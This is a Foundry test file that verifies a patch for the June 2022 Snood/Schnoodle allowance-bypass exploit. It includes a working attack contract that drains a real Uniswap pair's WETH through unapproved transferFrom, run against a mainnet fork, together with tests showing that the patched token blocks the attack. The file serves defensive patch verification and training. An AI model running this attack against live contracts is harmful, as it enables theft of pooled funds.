// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Snood / Schnoodle (Jun 2022) allowance bypass.
//
// The fix (patch/fix.diff): SchnoodleV9Base._spendAllowance passes the caller's standard
// `amount` to the OpenZeppelin ERC777 base unchanged, instead of dividing it by the reflect
// rate a second time (which truncated it to 0, so `require(allowance >= amount)` read
// `0 >= 0`). The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the SchnoodleV9 implementation the
// SNOOD proxy delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2022-06-Snood_exp --match-path test/Snood_patch.sol -vv

interface ISnood {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IWETH {
    function balanceOf(address) external view returns (uint256);
}

interface IPair {
    function sync() external;
    function getReserves() external returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

ISnood constant SNOOD = ISnood(0xD45740aB9ec920bEdBD9BAb2E863519E59731941); // proxy
address constant SNOOD_IMPL = 0xeAC2A259f3eBb8fD1097AECcaA62E73b6e43D5bF; // SchnoodleV9
IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IPair constant PAIR = IPair(0x0F6b0960d2569f505126341085ED7f0342b67DAe);
address constant ATTACKER = 0x180ea08644b123D8A3f0ECcf2a3b45A582075538;

/// The attack from test/Snood_exp.sol (testExploit), moved into its own contract so it can
/// run against both versions.
contract SnoodAttacker {
    function run() external {
        uint256 balance = SNOOD.balanceOf(address(PAIR));
        require(SNOOD.transferFrom(address(PAIR), address(this), balance - 1));
        PAIR.sync();
        require(SNOOD.transfer(address(PAIR), balance - 1));
        (uint112 a, uint112 b,) = PAIR.getReserves();
        uint256 amount0Out;
        if (b * 10_000 + (balance - 1) * 9970 == 0) {
            amount0Out = 0;
        } else {
            amount0Out = ((balance - 1) * 9970 * a) / (b * 10_000 + (balance - 1) * 9970);
        }
        PAIR.swap(amount0Out, 0, ATTACKER, "");
    }
}

contract SnoodPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xeac2a259f3ebb8fd1097aeccaa62e73b6e43d5bf.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_983_660);
        // anvil_state.json stores these three EOAs with code "0x00" (a snapshot artifact), so
        // ERC777 treats them as contracts and the sell-fee payout to them reverts with
        // "token recipient contract has no implementer". On mainnet at this block they have
        // no code; restore that so the control run reproduces the real exploit offline.
        vm.etch(0x6D257D2dB115947dc0C75d285B4396a03C577E2E, "");
        vm.etch(0x76D8057a98be823DAe57597118f3a02eea9ccFb6, "");
        vm.etch(0x8B4de256180CFEC54c436A470AF50F9EE2813dbB, "");
        vm.label(address(SNOOD), "SNOOD");
        vm.label(SNOOD_IMPL, "SchnoodleV9");
        vm.label(address(PAIR), "SNOOD/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(SNOOD_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the attacker drain the pair's WETH.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        assertEq(WETH.balanceOf(ATTACKER), 0);
        assertEq(SNOOD.allowance(address(PAIR), address(this)), 0);
        new SnoodAttacker().run();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("vulnerable: pair WETH left", WETH.balanceOf(address(PAIR)), 18);
        assertEq(WETH.balanceOf(ATTACKER), pairWethBefore - 1, "pair's WETH drained to the attacker");
    }

    /// The patched token: transferFrom without approval reverts, the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairSnoodBefore = SNOOD.balanceOf(address(PAIR));
        SnoodAttacker attacker = new SnoodAttacker();

        vm.expectRevert(bytes("ERC777: insufficient allowance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("patched: pair WETH", WETH.balanceOf(address(PAIR)), 18);
        emit log_named_uint("patched: pair SNOOD", SNOOD.balanceOf(address(PAIR)));
        assertEq(WETH.balanceOf(ATTACKER), 0, "attacker gets no WETH");
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(SNOOD.balanceOf(address(PAIR)), pairSnoodBefore, "pair keeps its SNOOD");
        assertEq(SNOOD.balanceOf(address(attacker)), 0, "attacker holds no SNOOD");
    }

    /// The patch keeps approvals working: an approved spender can move exactly its allowance,
    /// the allowance is reduced by what was spent, and nothing more can be taken.
    function test_patched_approvedTransferFromSpendsAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        uint256 amount = 1_000_000 ether; // 1M SNOOD

        // Fund alice from the pair's balance (an ordinary buy-side transfer).
        vm.prank(address(PAIR));
        SNOOD.transfer(alice, 3 * amount);
        assertEq(SNOOD.balanceOf(alice), 3 * amount);

        vm.prank(alice);
        SNOOD.approve(bob, 2 * amount);
        assertEq(SNOOD.allowance(alice, bob), 2 * amount);

        vm.prank(bob);
        assertTrue(SNOOD.transferFrom(alice, carol, amount));
        assertEq(SNOOD.balanceOf(carol), amount, "carol received the amount");
        assertEq(SNOOD.balanceOf(alice), 2 * amount, "alice paid the amount");
        assertEq(SNOOD.allowance(alice, bob), amount, "allowance reduced by the amount spent");

        // More than the remaining allowance is refused ...
        vm.prank(bob);
        vm.expectRevert(bytes("ERC777: insufficient allowance"));
        SNOOD.transferFrom(alice, carol, amount + 1 ether);

        // ... and exactly the remaining allowance is accepted, leaving it at zero.
        vm.prank(bob);
        assertTrue(SNOOD.transferFrom(alice, carol, amount));
        assertEq(SNOOD.balanceOf(carol), 2 * amount);
        assertEq(SNOOD.allowance(alice, bob), 0, "allowance fully spent");

        // A spender with no approval at all cannot move anything.
        vm.prank(carol);
        vm.expectRevert(bytes("ERC777: insufficient allowance"));
        SNOOD.transferFrom(alice, carol, 1 ether);
    }
}
